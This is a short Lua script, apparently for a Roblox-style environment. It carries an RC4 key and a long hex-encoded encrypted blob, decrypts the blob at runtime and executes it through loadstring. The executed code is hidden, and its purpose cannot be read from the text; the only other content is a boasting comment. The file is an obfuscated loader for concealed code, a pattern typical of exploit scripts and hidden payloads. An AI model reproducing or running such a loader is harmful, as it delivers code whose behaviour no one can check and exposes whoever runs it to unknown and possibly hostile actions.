--[[ ⚓ El Capitan on top ]]
local k="9ad402e95ca0f32000090ce5a39e02781ce1c00be697bc0889afe294d39095a7"
local d="e4fecd3ffa1cb02f452d595cdacba7e4e69a8f13cfa47f173e3d038278d93b13cadd6a9f61ea8b7a63f4a7ae4a1dd10938d4a340bf3ced7a0210a0ed3092ca6e03046a910a917dd068e61dd2eb3196ba48fc8a3b17f5680f52c45a91159f8e43aaf9e98ffb231e3c0f803056b09bb359e55f9b1fbf4bd45b9a032b854108d6259c603034577ff0e3c3907cde67fd9cb7d36428ffcf43a632f6f217bfca40172e21f3e26a0cec411e3c6b9c91c1663a35e4a6211e0b1cf62b0319fc2cf527385d74b73c558d257549a3d2167ec075f01835e8ca09e90c6010aa00b126f60734db6db4e889e1f59d9a24858c661cddc1cb7782315de0d9c9e71d69dd82aae327501abb88c85e61285ea3b28befb33aa60a601684e28d8cbfac9e6df6028202ce479771"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
